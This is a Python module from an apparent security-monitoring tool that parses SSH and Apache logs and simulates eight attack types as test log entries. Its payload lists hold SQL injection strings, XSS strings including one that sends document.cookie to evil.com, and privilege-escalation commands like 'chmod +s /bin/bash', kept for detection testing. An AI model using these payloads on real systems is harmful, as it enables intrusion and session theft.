"""
Log Collectors — real auth.log parser + simulation engine (8 attack types).
"""
import ipaddress
import os
import random
import re
import uuid
from datetime import datetime, timezone
from zoneinfo import ZoneInfo
from database.store import add_log
from config import settings

ATTACK_IPS = ["192.168.1.105", "10.0.0.44", "172.16.0.23",
              "45.33.32.156",  "198.51.100.22", "185.220.101.0"]
NORMAL_IPS = ["192.168.1.10", "192.168.1.20", "10.10.10.5", "192.168.0.50"]
USERS      = ["root", "admin", "ubuntu", "user1", "test", "guest", "deploy"]
EVENTS     = ["ssh_login", "ftp_login", "web_request", "sudo_attempt"]

SQLI_PAYLOADS = [
    "GET /search?q=' OR 1=1 -- HTTP/1.1",
    "POST /login username=admin'--&password=x",
    "GET /api/users?id=1 UNION SELECT * FROM users--",
    "GET /items?cat=1; DROP TABLE products--",
]
XSS_PAYLOADS = [
    "GET /comment?text=<script>alert(document.cookie)</script>",
    "POST /post body=<img src=x onerror=fetch('http://evil.com?c='+document.cookie)>",
    "GET /name=<svg onload=alert(1)>",
]
C2_IPS   = [
    "45.33.32.156", "198.51.100.22", "203.0.113.99", "91.108.4.0",
    "141.98.10.0", "185.220.101.0", "5.188.206.0", "193.32.162.0",
    "80.82.77.0", "23.129.64.0", "162.247.74.0", "199.87.154.0",
]
PRIV_CMDS = ["sudo su -", "chmod +s /bin/bash", "/etc/sudoers", "passwd root"]
_malware_simulation_index = 0


def _simulation_ip():
    return str(ipaddress.IPv4Address(0xC6120000 | (uuid.uuid4().int & 0xFFFF)))

# ── SSH auth-log parser ───────────────────────────────────────────────────────
_SYSLOG_PREFIX = re.compile(
    r'^(?:<\d{1,3}>)?(?P<timestamp>(?:[A-Z][a-z]{2}\s+\d{1,2}\s+\d{2}:\d{2}:\d{2}'
    r'|\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}(?:\.\d+)?(?:Z|[+-]\d{2}:?\d{2})?))'
    r'\s+(?P<hostname>\S+)\s+(?P<process>[\w./-]+)(?:\[\d+\])?:\s*(?P<message>.*)$'
)
_SSH_AUTH_PATTERNS = (
    re.compile(r'^Accepted (?P<method>password|publickey|keyboard-interactive/pam) for (?P<username>\S+) from (?P<ip>\S+)'),
    re.compile(r'^Failed (?P<method>password|publickey|keyboard-interactive/pam) for (?:(?P<invalid>invalid user) )?(?P<username>\S+) from (?P<ip>\S+)'),
    re.compile(r'^Invalid user (?P<username>\S+) from (?P<ip>\S+)'),
)
_APACHE_ACCESS = re.compile(
    r'^(?P<ip>\S+)\s+\S+\s+(?P<username>\S+)\s+'
    r'\[(?P<timestamp>[^\]]+)\]\s+"(?P<request>[^"]*)"\s+'
    r'(?P<status>\d{3})\s+\S+'
    r'(?:\s+"(?P<referer>[^"]*)"\s+"(?P<user_agent>[^"]*)")?\s*$'
)


def _normalize_syslog_timestamp(value):
    """Normalize syslog timestamps from the configured log timezone to UTC."""
    log_timezone = ZoneInfo(os.getenv("SENTINEL_LOG_TIMEZONE", "UTC"))
    try:
        parsed = datetime.fromisoformat(value.replace('Z', '+00:00'))
        if parsed.tzinfo is None:
            parsed = parsed.replace(tzinfo=log_timezone)
    except ValueError:
        now = datetime.now(log_timezone)
        parsed = datetime.strptime(
            f'{now.year} {value}', '%Y %b %d %H:%M:%S'
        ).replace(tzinfo=log_timezone)
        if parsed > now:
            parsed = parsed.replace(year=parsed.year - 1)
    return parsed.astimezone(timezone.utc).strftime('%Y-%m-%d %H:%M:%S')


def parse_auth_log_text(text):
    """Return normalized SSH events, line errors, ignored count, and line count."""
    events, errors = [], []
    ignored = 0
    lines = text.splitlines()
    for line_number, raw_line in enumerate(lines, start=1):
        if not raw_line.strip():
            continue
        prefix = _SYSLOG_PREFIX.match(raw_line)
        if not prefix:
            errors.append({"line": line_number, "message": "Unrecognized syslog format"})
            continue

        if not prefix.group('process').startswith('sshd'):
            ignored += 1
            continue

        message = prefix.group('message')
        match = None
        for pattern in _SSH_AUTH_PATTERNS:
            match = pattern.match(message)
            if match:
                break
        if not match:
            if re.match(r'^(Accepted|Failed|Invalid user)\b', message):
                errors.append({"line": line_number, "message": "Malformed SSH authentication event"})
            else:
                ignored += 1
            continue

        groups = match.groupdict()
        try:
            source_ip = str(ipaddress.ip_address(groups['ip']))
            timestamp = _normalize_syslog_timestamp(prefix.group('timestamp'))
        except ValueError as exc:
            errors.append({"line": line_number, "message": f"Invalid IP address or timestamp: {exc}"})
            continue

        status = 'success' if message.startswith('Accepted ') else 'failed'
        event_action = 'invalid_user' if groups.get('invalid') or message.startswith('Invalid user ') else (
            'auth_success' if status == 'success' else 'auth_failure'
        )
        events.append({
            "timestamp": timestamp,
            "hostname": prefix.group('hostname'),
            "source_ip": source_ip,
            "event_type": "ssh_login",
            "username": groups['username'],
            "status": status,
            "auth_method": groups.get('method') or "unknown",
            "event_action": event_action,
            "raw_log": raw_line,
        })
    return events, errors, ignored, len(lines)


def parse_auth_log(filepath="/var/log/auth.log"):
    """Parse and store SSH authentication events from an auth.log/secure file."""
    try:
        with open(filepath, 'r', errors='replace') as auth_file:
            text = ''.join(auth_file.readlines()[-500:])
    except FileNotFoundError:
        return []

    events, _, _, _ = parse_auth_log_text(text)
    return [add_log(
        event['source_ip'], event['event_type'], event['username'], event['status'],
        event['raw_log'], timestamp=event['timestamp'], hostname=event['hostname'],
        auth_method=event['auth_method'], event_action=event['event_action'],
    ) for event in events]


def parse_apache_access_log_text(text):
    """Return normalized Apache access events, line errors, ignored count, and line count."""
    events, errors = [], []
    lines = text.splitlines()
    for line_number, raw_line in enumerate(lines, start=1):
        if not raw_line.strip():
            continue
        match = _APACHE_ACCESS.match(raw_line)
        if not match:
            errors.append({"line": line_number, "message": "Malformed Apache access-log record"})
            continue

        fields = match.groupdict()
        request = fields['request'].split(None, 2)
        if len(request) != 3 or not request[2].startswith('HTTP/'):
            errors.append({"line": line_number, "message": "Malformed HTTP request line"})
            continue
        try:
            source_ip = str(ipaddress.ip_address(fields['ip']))
            timestamp = datetime.strptime(
                fields['timestamp'], '%d/%b/%Y:%H:%M:%S %z'
            ).astimezone(timezone.utc).strftime('%Y-%m-%d %H:%M:%S')
        except ValueError as exc:
            errors.append({"line": line_number, "message": f"Invalid IP address or timestamp: {exc}"})
            continue

        status_code = int(fields['status'])
        events.append({
            "timestamp": timestamp,
            "source_ip": source_ip,
            "event_type": "apache_access",
            "username": fields['username'] if fields['username'] != '-' else '-',
            "status": "success" if status_code < 400 else "failed",
            "method": request[0].upper(),
            "path": request[1],
            "status_code": status_code,
            "user_agent": fields.get('user_agent') or "",
            "raw_log": raw_line,
        })
    return events, errors, 0, len(lines)

# ── Simulation engine ─────────────────────────────────────────────────────────
def simulate_brute_force(ip=None):
    ip = ip or _simulation_ip()
    count = settings.ssh_brute_force_threshold + 1
    for _ in range(count):
        add_log(ip, 'ssh_login', 'root', 'failed',
                f'[SIM] Failed password for root from {ip} port {random.randint(40000,60000)} ssh2')
    return ip, count

def simulate_port_scan(ip=None):
    ip = ip or _simulation_ip()
    ports = random.sample(range(1, 65535), 11)
    for p in ports:
        add_log(ip, 'port_scan', '-', 'unknown',
                f'[SIM] Port scan from {ip} to port {p}')
    return ip, len(ports)

def simulate_malware(ip=None):
    global _malware_simulation_index
    if ip is None:
        ip = C2_IPS[_malware_simulation_index % len(C2_IPS)]
        _malware_simulation_index += 1
    for _ in range(4):
        add_log(ip, 'web_request', '-', 'success',
                f'[SIM] C2 beacon to {ip} POST /gate.php bytes=1024')
    return ip

def simulate_sql_injection(ip=None):
    ip = ip or _simulation_ip()
    payload = "GET /search?q=1 UNION SELECT password FROM users"
    add_log(ip, 'web_request', '-', 'failed', f'[SIM] {payload} from {ip}')
    return ip

def simulate_xss(ip=None):
    ip = ip or _simulation_ip()
    payload = "GET /comment?q=<script>alert(1)</script>"
    add_log(ip, 'web_request', '-', 'failed', f'[SIM] {payload} from {ip}')
    return ip

def simulate_privilege_escalation(ip=None):
    ip = ip or _simulation_ip()
    cmd = random.choice(PRIV_CMDS)
    user = random.choice(["www-data", "nobody", "user1"])
    add_log(ip, 'sudo_attempt', user, 'failed',
            f'[SIM] {user} ran: {cmd} from {ip}')
    return ip

def simulate_lateral_movement(ip=None):
    ip = ip or _simulation_ip()
    users = [f'sim-user-{index}' for index in range(settings.ssh_multi_account_threshold + 1)]
    for user in users:
        add_log(ip, 'ssh_login', user, 'success',
                f'[SIM] Accepted password for {user} from {ip}')
    return ip

def simulate_data_exfiltration(ip=None):
    ip = ip or _simulation_ip()
    total = 0
    for _ in range(6):
        nb = 1_000_000
        total += nb
        add_log(ip, 'data_transfer', '-', 'success',
                f'[SIM] Data transfer from {ip} bytes={nb}')
    return ip, total // 1_000_000

def simulate_mixed(n=10):
    for scenario in (
        simulate_brute_force, simulate_port_scan, simulate_malware,
        simulate_sql_injection, simulate_xss, simulate_privilege_escalation,
        simulate_lateral_movement, simulate_data_exfiltration,
    ):
        scenario()

SIM_MAP = {
    "brute_force":          simulate_brute_force,
    "port_scan":            simulate_port_scan,
    "malware":              simulate_malware,
    "sql_injection":        simulate_sql_injection,
    "xss":                  simulate_xss,
    "privilege_escalation": simulate_privilege_escalation,
    "lateral_movement":     simulate_lateral_movement,
    "data_exfiltration":    simulate_data_exfiltration,
    "mixed":                simulate_mixed,
}
